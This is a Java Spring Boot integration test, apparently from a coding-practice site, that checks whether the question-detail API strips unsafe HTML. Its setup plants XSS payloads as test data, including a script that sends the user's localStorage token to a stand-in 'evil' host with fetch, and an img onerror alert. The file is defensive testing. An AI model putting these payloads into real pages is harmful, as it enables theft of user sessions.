package com.codedojo.controller;

import com.baomidou.mybatisplus.core.conditions.query.QueryWrapper;
import com.codedojo.mapper.AppUserMapper;
import com.codedojo.mapper.QuestionMapper;
import com.codedojo.model.entity.auth.AppUser;
import com.codedojo.model.entity.question.Question;
import com.codedojo.security.JwtUtil;
import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.boot.test.autoconfigure.web.servlet.AutoConfigureMockMvc;
import org.springframework.boot.test.context.SpringBootTest;
import org.springframework.test.web.servlet.MockMvc;

import static org.assertj.core.api.Assertions.assertThat;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.get;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.status;

/** BUG-004：题面出口（详情接口）必须清洗，前端渲染的就是这份 HTML。 */
@SpringBootTest
@AutoConfigureMockMvc
class QuestionContentSanitizeTest {

    private static final String SLUG = "sanitize-test";

    @Autowired
    private MockMvc mockMvc;
    @Autowired
    private JwtUtil jwtUtil;
    @Autowired
    private AppUserMapper appUserMapper;
    @Autowired
    private QuestionMapper questionMapper;

    private Long userId;
    private Long questionId;
    private String token;

    @BeforeEach
    void setUp() {
        AppUser u = new AppUser();
        u.setUsername("sanitize_user");
        u.setPasswordHash("x");
        u.setRole("USER");
        appUserMapper.insert(u);
        userId = u.getId();
        token = jwtUtil.generate(userId, u.getUsername(), "USER");

        Question q = new Question();
        q.setSlug(SLUG);
        q.setTitle("Sanitize Test");
        q.setDifficulty(1);
        q.setContentHtml("<p>正常题面</p><script>fetch('//evil/'+localStorage.token)</script>");
        q.setInputFormat("<p>输入格式</p><img src=x onerror=\"alert(1)\">");
        q.setOutputFormat("<p>输出格式</p>");
        q.setConvertStatus("ok");
        questionMapper.insert(q);
        questionId = q.getId();
    }

    @AfterEach
    void cleanup() {
        questionMapper.deleteById(questionId);
        appUserMapper.deleteById(userId);
    }

    @Test
    void detailHtmlIsSanitized() throws Exception {
        String body = mockMvc.perform(get("/api/questions/" + SLUG)
                        .header("Authorization", "Bearer " + token))
                .andExpect(status().isOk())
                .andReturn().getResponse().getContentAsString();

        assertThat(body).doesNotContain("<script").doesNotContain("localStorage.token")
                .doesNotContain("onerror").doesNotContain("alert(1)");
        assertThat(body).contains("正常题面").contains("输入格式").contains("输出格式");
    }
}
